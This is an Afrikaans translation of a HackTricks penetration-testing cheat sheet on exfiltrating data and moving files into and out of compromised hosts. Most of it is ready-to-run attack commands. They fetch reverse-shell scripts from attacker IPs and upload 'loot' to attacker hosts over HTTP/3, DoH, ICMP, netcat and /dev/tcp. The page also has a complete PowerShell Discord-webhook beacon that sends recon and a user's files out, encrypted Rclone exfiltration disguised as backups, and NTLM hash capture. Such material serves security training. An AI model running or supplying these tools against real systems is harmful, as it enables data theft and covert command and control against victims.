# Exfiltration

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> Vir ’n end-tot-end-voorbeeld van hoe om buit in `C:\Users\Public` te stoor en dit met Rclone te eksfiltreer om wettige rugsteun na te boots, raadpleeg die werkvloei hieronder.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## Domeine wat algemeen gewitlys word om inligting te eksfiltreer

Besoek [https://lots-project.com/](https://lots-project.com/) om domeine te vind wat algemeen gewitlys word en misbruik kan word

## Kopieer&Plak Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### Laai lêers op

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer wat GET- en POST-versoeke druk (ook opskrifte)**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Python-module [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### **HTTPS-bediener**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

As die egress-kontroles ingestel is om klassieke **TCP/443**-inspeksie te doen, maar **UDP/443** toelaat, kan die afdwinging van **HTTP/3** die oordrag na **QUIC** verskuif in plaas van TLS-over-TCP. Die aanvaller se eindpunt benodig inheemse HTTP/3-ondersteuning (byvoorbeeld ’n reverse proxy of oplaai-eindpunt wat reeds `Alt-Svc: h3` adverteer).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

’n Navorsingsartikel uit 2025 (QUIC-Exfil) het bevind dat QUIC se geënkripteerde opskrifte en dinamiese adresveranderings opsporing van data-uitvoer op firewallvlak moeiliker kan maak as TLS- of DNS-gebaseerde kanale, en het ’n server-preferred-address-metode gedemonstreer wat data-uitvoer as migrasie van ’n bedienerkantverbinding vermom.<sup>[[9]](#references)</sup>

### Vooraf ondertekende / gedelegeerde oplaaie na objekberging

Wanneer jy ’n kortlewende **signed URL** kan skep of bekom, het die slagoffer net ’n gewone HTTPS-kliënt nodig. Dit vermy die installering van cloud-SDK’s of langlewende geloofsbriewe op die gasheer.<sup>[[8]](#references)</sup> Dit kan ook by gewone objekbergingverkeer inskakel.

**Linux / macOS (AWS S3 vooraf ondertekende `PUT`)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (AWS S3 pre-signed `PUT`)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**Azure Blob SAS URL**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Notes:
- Pre-signed URLs / SAS tokens beperk gewoonlik die **path**, **HTTP method** en **expiration**.<sup>[[8]](#references)[[10]](#references)</sup>
- Vir Azure Blob `Put Blob` is `x-ms-blob-type: BlockBlob` verpligtend.<sup>[[10]](#references)</sup>
- Hierdie patroon werk goed met `curl`, `Invoke-WebRequest` of enige pasgemaakte implant wat ’n rou HTTPS `PUT` kan uitvoer.

### goshs

[goshs](https://github.com/patrickhener/goshs) is ’n plaasvervanger vir `python3 -m http.server` wat uit ’n enkele binary bestaan.<sup>[[4]](#references)</sup>
Dit ondersteun upload, download, WebDAV, SFTP, SMB, TLS, authentication, share links en OOB collaboration-features (DNS, SMTP, NTLM hash capture).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## Webhooks (Discord/Slack/Teams) for C2 & Data Exfiltration

Webhooks is skryfalleen-HTTPS-eindpunte wat JSON en opsionele lêeronderdele aanvaar. Hulle word gewoonlik by vertroude SaaS-domeine toegelaat en vereis geen OAuth/API-sleutels nie, wat hulle nuttig maak vir beaconing en exfiltration met min wrywing.<sup>[[5]](#references)[[6]](#references)</sup>

Sleutelidees:
- Endpoint: Discord gebruik https://discord.com/api/webhooks/<id>/<token>
- POST multipart/form-data met ’n onderdeel genaamd payload_json wat {"content":"..."} bevat, en opsionele lêeronderdele genaamd file.
- Operator-luspatroon: periodieke beacon -> directory recon -> geteikende file exfil -> recon-dump -> slaap. HTTP 204 NoContent/200 OK bevestig aflewering.

PowerShell PoC (Discord):

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notas:
- Soortgelyke patrone geld vir ander samewerkingsplatforms (Slack/Teams) wat hul inkomende webhooks gebruik; pas die URL en JSON-skema dienooreenkomstig aan.
- Vir DFIR van Discord Desktop-kasartefakte en herstel van webhooks/API, sien die verwante bladsy hieronder.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## Registerartefakte as 'n terugvoerkanaal

Wanneer kode reeds in 'n build- of dokumentasiewerker uitgevoer word en by 'n pakketregister kan aanmeld, kan die register self 'n terugvoerkanaal wees. In die GemStuffer-voorbeelde het een payload 'n **nuwe gem** met opgehaalde responslêers gebou en probeer om dit deur RubyGems se `/api/v1/gems` te stoot; 'n ander een het die opgehaalde respons in `README.md` geskryf, sy `.yardopts`-laaier verwyder en probeer om 'n **nuwe weergawe van dieselfde gem** te publiseer. Dit verskil van 'n haakplek tydens installasie en vereis 'n geldige publikasiebewys en uitgaande toegang tot die register.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

'n Tweede variant het die register se **webhook-konfigurasie as berging** gebruik, nie as 'n uitgaande terugbel nie. Dit het 'n respons met zlib saamgepers, dit met URL-veilige Base64 geënkodeer, opvulling verwyder en dit in genommerde URL-segmente van hoogstens 220 karakters verdeel. Met 'n sleutel wat webhooks mag bestuur, aanvaar `POST /api/v1/web_hooks` `gem_name` en `url`; `GET /api/v1/web_hooks.json` lys die gestoorde URL's vir daardie rekening. Genommerde segmente plus 'n eindmerker stel 'n gemagtigde leser in staat om die data te rekonstrueer. Die voorbeeld se `example.com`-gasheer was slegs 'n plekhouer in die gestoorde waarde, nie bewys van 'n werkende C2-eindpunt of suksesvolle aflewering nie.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Vir die aanvanklike [YARD `.yardopts` execution path](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds) is die registry-kanaal slegs ’n moontlikheid ná uitvoering. ’n Suksesvolle `POST` of later leesbare artefak moet afsonderlik waargeneem word; die aangehaalde voorbeelde toon hoofsaaklik pogings tot publikasie en registrasie.<sup>[[12]](#references)[[13]](#references)</sup>

## Rclone (cloud-/object-storage-exfiltration)

Moderne operateurs **stoor buit dikwels eers plaaslik** en gebruik dan [Rclone](https://rclone.org/) om die oordrag soos ’n normale rugsteun- of sinchroniseringstaak te laat lyk. ’n Praktiese patroon is:

1. ’n Normale remote (`s3`, `webdav`, `drive`, `mega`, ...)
2. ’n `crypt`-omhulsel sodat **inhoud en lêername aan die kliëntkant geënkripteer word**
3. ’n Opsionele `chunker`-omhulsel as die verskaffer beperkings op objekgroottes toepas, of as jy kleiner oplaaieenhede wil hê.

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Notas:
- `crypt` kan beide lêerinhoud en -name enkripteer.<sup>[[3]](#references)</sup>
- `chunker` verdeel groot lêers deursigtig en stel hulle weer saam wanneer dit afgelaai word.<sup>[[11]](#references)</sup>
- `rclone.conf` stoor `crypt`-geheime in ’n **verdoeselde** vorm, nie as sterk beskerming van data in rus nie.<sup>[[3]](#references)</sup> Vir kortstondige bewerkings, verkies ’n toegewyde tydelike konfigurasie en verwyder dit daarna. As jy dit langer moet behou, verkies geënkripteerde konfigurasiehantering (`RCLONE_CONFIG_PASS` / `--password-command`) bo ’n onverwerkte `rclone.conf` op skyf.<sup>[[11]](#references)</sup>
- As die teiken reeds met **OneDrive**, **Google Drive** of **Dropbox** sinkroniseer, kan die kopiëring van buit na die gesinkroniseerde gids meelif op ’n reeds goedgekeurde kliënt, eerder as om ’n nuwe oordragbinêre lêer neer te sit.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### FTP-bediener (python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### FTP-bediener (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### FTP-bediener (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### **Windows**-kliënt

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali as bediener

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

Of skep ’n smb share **met samba**:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) is ’n enkelbinêre alternatief wat lêers oor SMB aanbied en NTLM-hashes van kliënte wat koppel, vaslê.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

Die aanvaller moet SSHd laat loop.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

As die slagoffer SSH het, kan die aanvaller ’n gids vanaf die slagoffer op die aanvaller se stelsel mount.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### Laai lêer van slagoffer af

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### Laai ’n lêer na die slagoffer op

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

danksy **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## DNS over HTTPS (DoH)

As klassieke UDP/53 DNS raserig is of geblokkeer word, maar uitgaande HTTPS breedweg toegelaat word, kan die gebruiklike DNS-label-exfiltration-patroon in **DoH**-versoeke aan ’n publieke resolver verpak word. Hou elke label ver onder die DNS-limiet van 63 grepe en gebruik ’n DNS-veilige alfabet soos Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

Op die gesaghebbende DNS-bediener vir `exf.attacker.tld`, sorteer die navrae volgens die numeriese voorvoegsel en rekonstrueer die Base32-stroom. Dit hou die vervoer binne HTTPS na die resolver, in plaas van klassieke UDP/53 DNS.<sup>[[2]](#references)</sup>

Vir volledige tweerigting-DNS-tonnelgereedskap (`iodine`, `dnscat2`, ens.), kyk na [die tonnelbladsy](tunneling-and-port-forwarding.md).

## **SMTP**

As jy data na ’n SMTP-bediener kan stuur, kan jy met python ’n SMTP-bediener skep om die data te ontvang:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) kan vinnig ’n SMTP-bediener opstel om e-pos-terugroepe tydens OOB-exfiltrasiescenario’s op te vang.<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Ontvange e-posse en callbacks word direk in die terminale afvoer vertoon.
Kan met die DNS-callback-bediener gekombineer word vir volledige OOB-dekking:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

By verstek in XP en 2003 (in ander moet dit uitdruklik tydens installasie bygevoeg word)

In Kali, **begin TFTP-bediener**:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**TFTP-bediener in Python:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

In **victim**, koppel aan die Kali-bediener:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Laai ’n lêer af met ’n PHP-oneliner:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Slagoffer**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

Die `debug.exe`-program laat jou nie net binaries inspekteer nie, maar kan dit ook **uit heksadesimale data herbou**. Dit beteken dat `debug.exe` die binêre lêer kan genereer as jy die heksadesimale data daarvan verskaf. Dit is egter belangrik om daarop te let dat debug.exe beperk is tot die samestelling van lêers van tot 64 kb.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Kopieer-plak dan die teks in die windows-shell, en ’n lêer met die naam nc.exe sal geskep word.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Lêers na Windows oordra](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google Public DNS - DNS-over-HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Rclone `crypt`-backend](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Discord as ’n C2 en die kasbewyse wat agterbly](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Discord Webhooks – Voer Webhook uit](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Discord Forensic Suite (kasontleder)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Laai objekte op met vooraf ondertekende URL’s - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: Benut QUIC se Server Preferred Address-funksie om data-eksfiltrasie-aanvalle uit te voer](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob (REST API) - Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Rclone-dokumentasie](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – Ondersoek van RubyGems en RubyDoc](https://www.rubyhack.ai/)
- [13] [JFrog Security Research – GemStuffer-analise](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [RubyGems.org API – gem- en webhook-metodes](https://guides.rubygems.org/rubygems-org-api/)

{{#include ../banners/hacktricks-training.md}}
